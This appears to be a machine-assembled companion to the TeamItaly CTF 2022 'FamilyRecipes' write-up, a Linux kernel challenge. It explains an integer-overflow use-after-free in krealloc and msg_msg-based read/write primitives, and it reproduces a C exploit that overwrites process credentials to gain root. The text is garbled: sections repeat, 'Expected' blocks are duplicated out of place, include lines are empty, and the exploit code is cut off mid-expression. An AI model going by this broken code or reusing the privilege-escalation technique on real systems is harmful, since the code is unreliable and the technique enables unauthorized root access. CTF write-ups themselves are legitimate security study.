# TeamItaly CTF 2022

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-07C4F69049B16F1E`
> Repository: TeamItaly/TeamItalyCTF-2022
> Original path: FamilyRecipes/README.md
> Source: https://github.com/TeamItaly/TeamItalyCTF-2022/blob/56f6d1c2a951132080269782c451692150518d44/FamilyRecipes/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** TeamItalyCTF 2022
**Difficulty:** 

## Description

This is a Linux kernel exploitation challenge, presented as a custom Linux kernel module. The module gives the users the ability to save some recipes inside the kernel memory and interact with them. Every recipe is saved inside the kernel memory as a struct recipe: The fields buf and bufsize will contain the recipe and its size respectively; the field public will determine if the recipe is readable or not from the other users and the field owner_uid will contain the uid of the recipe owner, who is the user that created it. The module contains a global variable manager which contains an array of pointers to recipe struct, which will be the list of recipes, and the number of currently saved recipes: The user has 5 different available commands to interact with the recipes:

## Concept

This is a Linux kernel exploitation challenge, presented as a custom Linux kernel module. The module gives the users the ability to save some recipes inside the kernel memory and interact with them. Every recipe is saved inside the kernel memory as a struct recipe: The fields buf and bufsize will contain the recipe and its size respectively; the field public will determine if the recipe is readable or not from the other users and the field owner_uid will contain the uid of the recipe owner, who is the user that created it. The module contains a global variable manager which contains an array of pointers to recipe struct, which will be the list of recipes, and the number of currently saved recipes: The user has 5 different available commands to interact with the recipes:

## Objective

Note: this section will present the common goals of a kernel exploitation challenge and the usual methods/techniques to get to them. So, if you're already comfortable with kernel pwning, then you could easily skip this section and jump to the next one here. In the usual userland exploitation challenge scenario, the goal of the user is to pop a shell. In a kernel exploitation challenge the most common goal is a bit different: the user starts being already inside a shell with arbitrary code execution. What they need to do is to escalate privileges or to execute code in privileged mode. The flag could be, like in this challenge, stored in the file system, readable only with root privileges. The

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Kernel Configuration
- Use-After-Free
- Obtaining the Use-After-Free
- Obtaining the primitives

## Tools

netcat, gdb, file

## Phases

### analysis: Kernel Configuration

This challenge was built using the 5.19.0 version of the Linux kernel, which was the last available stable version when the challenge was created. When building it, some configuration were updated. Here the most relevant ones: The first configuration hardens the freelist pointer by performing some obfuscation on it (source). With the last two configurations the modprobe_path variable will still be writable, but it will not be used anymore. The kernel will just use the static one taken from the c

```bash
scripts/config --enable SLAB_FREELIST_HARDENED

# Modprobe trick mitigation
scripts/config --enable STATIC_USERMODEHELPER
scripts/config --set-str STATIC_USERMODEHELPER_PATH /sbin/usermode-helper
```

### analysis: Use-After-Free

The Use-After-Free is triggered by the behavior of the krealloc function. From the docs: The description clearly states that the object will be freed if the new_size param is set to 0 and the pointer p is not NULL. This can lead to a Use-After-Free vulnerability since the challenge doesn't perform any check on the new_size parameter.

```c
NAME
    krealloc - reallocate memory. The contents will remain unchanged.
SYNOPSIS
    void * krealloc(const void * p, size_t new_size, gfp_t flags);
ARGUMENTS
    p - object to reallocate memory for.
    new_size - how many bytes of memory are required.
    flags - the type of memory to allocate.
DESCRIPTION
    The contents of the object pointed to are preserved up to the lesser of the new and old sizes.
    If p is NULL, krealloc behaves exactly like kmalloc. If new_size is 0 and p is not a NULL pointer,
    Sthe object pointed to is freed.
```

### analysis: Obtaining the Use-After-Free

Let's start focusing on the following snippet of code, which is the one executed when the user uses the CMD_ALLOC for allocating a new recipe: The first step for exploiting this challenge consists in triggering the integer overflow by adding 256 new recipes. This will increment the variable manager.num_of_recipes by one for 256 times, which means bringing it to 0. The just overflowed value is a multiplier in the new_size parameter passed to the krealloc function call, which should reallocate the

```c
// Signature
krealloc(const void * p, size_t new_size, gfp_t flags);
// Call
krealloc(manager.recipes_list, sizeof(recipe_t *) * manager.num_of_recipes, GFP_KERNEL);
```

**Expected:** switch (cmd) {
    case CMD_ALLOC: {

        [...]

        manager.num_of_recipes++;

        if (manager.recipes_list == NULL) {
            tmp = kmalloc(sizeof(recipe_t *) * manager.num_of_recipes, GFP_KERNEL);
        } else {
            tmp = krealloc(manager.recipes_list, sizeof(recipe_t *) * manager.num_of_recipes, GFP_KERNEL);
        }

        if (ZERO_OR_NULL_PTR(tmp)) {
            printk(KERN_INFO "[CHALL] [ERR] (Re)allocation failed\n");
            manager.num_of_recipes--;
            goto error;
        }

        [...]

### analysis: Obtaining the primitives

The variable manager.recipes_list still holds the pointer to the freed memory area. The freed area currently contains an array of 255 pointers, each of them pointing to a recipe structure. The challenge provides different commands that interact with those structures. If one of the elements of the array is changed to point to some other location in the kernel memory, the commands performed afterwards will actually act on that location, instead of acting over the originally-pointed recipe structur

```c
// Source: https://elixir.bootlin.com/linux/v4.19.98/source/include/linux/msg.h

struct msg_msg {
    struct list_head m_list;
    long m_type;
    size_t m_ts;        /* message text size */
    struct msg_msgseg *next;
    void *security;
    /* the actual message follows immediately */
};
```

**Expected:** / # cat /proc/kallsyms | grep "clear_tasks_mm_cpumask"
ffffffff8106f090 T clear_tasks_mm_cpumask
...
static int __init init_dev(void) {
    printk(KERN_INFO "tasks offset wrt task_struct = 0x%lx\n", offsetof(struct task_struct, tasks));
    printk(KERN_INFO "cred offset wrt task_struct = 0x%lx\n", offsetof(struct task_struct, cred));
    printk(KERN_INFO "pid offset wrt task_struct = 0x%lx\n", offsetof(struct task_struct, pid));
    printk(KERN_INFO "uid offset wrt cred = 0x%lx\n", offsetof(struct cred, uid));
    printk(KERN_INFO "gid offset wrt cred = 0x%lx\n", offsetof(struct cred, gid));
    [...] // There's several other credentials inside the cred struct
    return 0;
}
...
[    2.430223] tasks offset wrt task_struct = 0x458
[    2.430264] cred offset wrt task_struct = 0x728
[    2.430276] pid offset wrt task_struct = 0x560
[    2.430294] uid offset wrt cred = 0x4
[    2.430315] gid offset wrt cred = 0x8
...
// Source code: https://elixir.bootlin.com/linux/latest/source/include/linux/cred.h#L110

struct cred {
    [...]

    kuid_t        uid;        /* real UID of the task */
    kgid_t        gid;        /* real GID of the task */
    kuid_t        suid;        /* saved UID

### analysis: Obtaining the primitives (command 2)

The variable manager.recipes_list still holds the pointer to the freed memory area. The freed area currently contains an array of 255 pointers, each of them pointing to a recipe structure. The challenge provides different commands that interact with those structures. If one of the elements of the array is changed to point to some other location in the kernel memory, the commands performed afterwards will actually act on that location, instead of acting over the originally-pointed recipe structur

```c
#define MSG_SIZE 2040 - 48

// Prepare structure
struct {
    long mtype;
    char mtext[MSG_SIZE];
} msg;
msg.mtype = 1;
memset(msg.mtext, 0x41, MSG_SIZE - 1);
msg.mtext[MSG_SIZE] = 0;

// Post message - allocate msg_msg
int msqid = msgget(IPC_PRIVATE, 0644 | IPC_CREAT);
msgsnd(msqid, &msg, sizeof(msg.mtext), 0);
```

**Expected:** / # cat /proc/kallsyms | grep "clear_tasks_mm_cpumask"
ffffffff8106f090 T clear_tasks_mm_cpumask
...
static int __init init_dev(void) {
    printk(KERN_INFO "tasks offset wrt task_struct = 0x%lx\n", offsetof(struct task_struct, tasks));
    printk(KERN_INFO "cred offset wrt task_struct = 0x%lx\n", offsetof(struct task_struct, cred));
    printk(KERN_INFO "pid offset wrt task_struct = 0x%lx\n", offsetof(struct task_struct, pid));
    printk(KERN_INFO "uid offset wrt cred = 0x%lx\n", offsetof(struct cred, uid));
    printk(KERN_INFO "gid offset wrt cred = 0x%lx\n", offsetof(struct cred, gid));
    [...] // There's several other credentials inside the cred struct
    return 0;
}
...
[    2.430223] tasks offset wrt task_struct = 0x458
[    2.430264] cred offset wrt task_struct = 0x728
[    2.430276] pid offset wrt task_struct = 0x560
[    2.430294] uid offset wrt cred = 0x4
[    2.430315] gid offset wrt cred = 0x8
...
// Source code: https://elixir.bootlin.com/linux/latest/source/include/linux/cred.h#L110

struct cred {
    [...]

    kuid_t        uid;        /* real UID of the task */
    kgid_t        gid;        /* real GID of the task */
    kuid_t        suid;        /* saved UID

### analysis: Obtaining the primitives (command 3)

The variable manager.recipes_list still holds the pointer to the freed memory area. The freed area currently contains an array of 255 pointers, each of them pointing to a recipe structure. The challenge provides different commands that interact with those structures. If one of the elements of the array is changed to point to some other location in the kernel memory, the commands performed afterwards will actually act on that location, instead of acting over the originally-pointed recipe structur

```c
typedef struct recipe {
    char *buf;                    // +0x0
    unsigned long bufsize;        // +0x8
    unsigned int public;        // +0x10
    uid_t owner_uid;            // +0x14
} recipe_t;
```

**Expected:** / # cat /proc/kallsyms | grep "clear_tasks_mm_cpumask"
ffffffff8106f090 T clear_tasks_mm_cpumask
...
static int __init init_dev(void) {
    printk(KERN_INFO "tasks offset wrt task_struct = 0x%lx\n", offsetof(struct task_struct, tasks));
    printk(KERN_INFO "cred offset wrt task_struct = 0x%lx\n", offsetof(struct task_struct, cred));
    printk(KERN_INFO "pid offset wrt task_struct = 0x%lx\n", offsetof(struct task_struct, pid));
    printk(KERN_INFO "uid offset wrt cred = 0x%lx\n", offsetof(struct cred, uid));
    printk(KERN_INFO "gid offset wrt cred = 0x%lx\n", offsetof(struct cred, gid));
    [...] // There's several other credentials inside the cred struct
    return 0;
}
...
[    2.430223] tasks offset wrt task_struct = 0x458
[    2.430264] cred offset wrt task_struct = 0x728
[    2.430276] pid offset wrt task_struct = 0x560
[    2.430294] uid offset wrt cred = 0x4
[    2.430315] gid offset wrt cred = 0x8
...
// Source code: https://elixir.bootlin.com/linux/latest/source/include/linux/cred.h#L110

struct cred {
    [...]

    kuid_t        uid;        /* real UID of the task */
    kgid_t        gid;        /* real GID of the task */
    kuid_t        suid;        /* saved UID

### exploitation: Exploit

Here the full exploit script:

```c
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 

#define CHALLENGE_DRIVER "/dev/chall"

// Commands
#define CMD_ALLOC 1337
#define CMD_DELETE 1338
#define CMD_READ 1339
#define CMD_INFO 1340
#define CMD_TOGGLE 1341

// Message buffer
#define MSG_SIZE 2040 - 48

// Init task address
#define INIT_TASK 0xffffffff828149c0

// Task structure offsets
#define TASKS_OFF 0x458
#define CRED_OFF 0x728
#define PID_OFF 0x560
#define CRED_UID_OFF 0x4
#define CRED_EUID_OFF 0x14

// Recipe structure offsets
#define PUBLIC_OFF 0x10
#define UID_OFF 0x14

typedef union request {

    struct alloc {
        unsigned long idx;
        char* buf;
        unsigned long bufsize;
        unsigned int public;
    } alloc;

    struct delete {
        unsigned long idx;
    } delete;

    struct read {
        unsigned long idx;
        char *buf;
        unsigned long bufsize;
    } read;

    struct info {
        unsigned long idx;
        unsigned long bufsize;
        unsigned int public;
        uid_t owner_uid;
    } info;

    struct toggle {
        unsigned long idx;
    } toggle;

} request_t;

static int fd;
static request_t request;

// Useful interaction functions
int dev_alloc(char *buf, unsigned int public) {
    request.alloc.buf = buf;
    request.alloc.bufsize = strlen(buf);
    request.alloc.public = public;
    return ioctl(fd, CMD_ALLOC, &request);
}

int dev_delete(unsigned long idx) {
    request.delete.idx = idx;
    return ioctl(fd, CMD_DELETE, &request);
}

int dev_read(unsigned long idx, char *buf, unsigned long bufsize) {
    request.read.idx = idx;
    request.read.buf = buf;
    request.read.bufsize = bufsize;
    return ioctl(fd, CMD_READ, &request);
}

int dev_info(unsigned long idx) {
    int res;
    request.info.idx = idx;
    res = ioctl(fd, CMD_INFO, &request);
    return res;
}

int dev_toggle(unsigned long idx) {
    request.toggle.idx = idx;
    return ioctl(fd, CMD_TOGGLE, &request);
}

// Read 32-bit primitive
unsigned int read_int(unsigned long where) {

    // Prepare structure
    struct {
        long mtype;
        char mtext[MSG_SIZE];
    } msg;
    msg.mtype = 1;
    memset(msg.mtext, 0x41, MSG_SIZE - 1);
    msg.mtext[MSG_SIZE] = 0;

    // Set first controllable pointer to -0x14
    unsigned long *ptr = (unsigned long *) msg.mtext;
    ptr[0] = where - UID_OFF;

    // Post message - allocate msg_msg
    int msqid = msgget(IPC_PRIVATE, 0644 | IPC_CREAT);
    msgsnd(msqid, &msg, sizeof(msg.mtext), 0);

    // Read
    dev_info(6);

    // Receive message - free msg_msg
    msgrcv(msqid, &msg, sizeof(msg.mtext), 0, IPC_NOWAIT);

    return request.info.owner_uid;
}

// Read 64-bit primitive
unsigned long read_long(unsigned long where) {

    unsigned long p1, p2;
    p1 = read_int(where);
    p2 = read_int(where + 4);
    return p1 | (p2 -0x10
    unsigned long *ptr = (unsigned long *) msg.mtext;
    ptr[0] = where - PUBLIC_OFF;

    // Post message - allocate msg_msg
    int msqid = msgget(IPC_PRIVATE, 0644 | IPC_CREAT);
    msgsnd(msqid, &msg, sizeof(msg.mtext), 0);

    // Write
    dev_toggle(6);

    // Receive message - free msg_msg
    msgrcv(msqid, &msg, sizeof(msg.mtext), 0, IPC_NOWAIT);

    return 0;
}

int main(int argc, char **argv) {

    // Open challenge driver
    printf("[*] Opening challenge driver...\n");
    fd = open(CHALLENGE_DRIVER, O_RDWR | O_NONBLOCK);

    // Trigger integer overflow and UAF
    printf("[*] Triggering free on recipes list memory...\n");
    for (int i = 0; i < 256; i++) {
        dev_alloc("Hello, world! :)", true);
    }

    // Iterate over Kernel tasks structures to find current process' credentials
    printf("[+] current uid = %u, current eid = %u\n", getuid(), geteuid());

    printf("[*] Starting iteration on tasks list to find current process...\n");
    unsigned long cur = INIT_TASK, cred;
    unsigned int pid;
    unsigned int this_pid = getpid();
    while (2) {
        pid = read_int(cur + PID_OFF);
        if (pid == this_pid) {
            cred = read_long(cur + CRED_OFF);
            printf("[+] Found current process. Current
```

## Source

- Repository: `TeamItaly/TeamItalyCTF-2022`
- Path: `FamilyRecipes/README.md`
- Commit: `56f6d1c2a951132080269782c451692150518d44`
- URL: https://github.com/TeamItaly/TeamItalyCTF-2022/blob/56f6d1c2a951132080269782c451692150518d44/FamilyRecipes/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
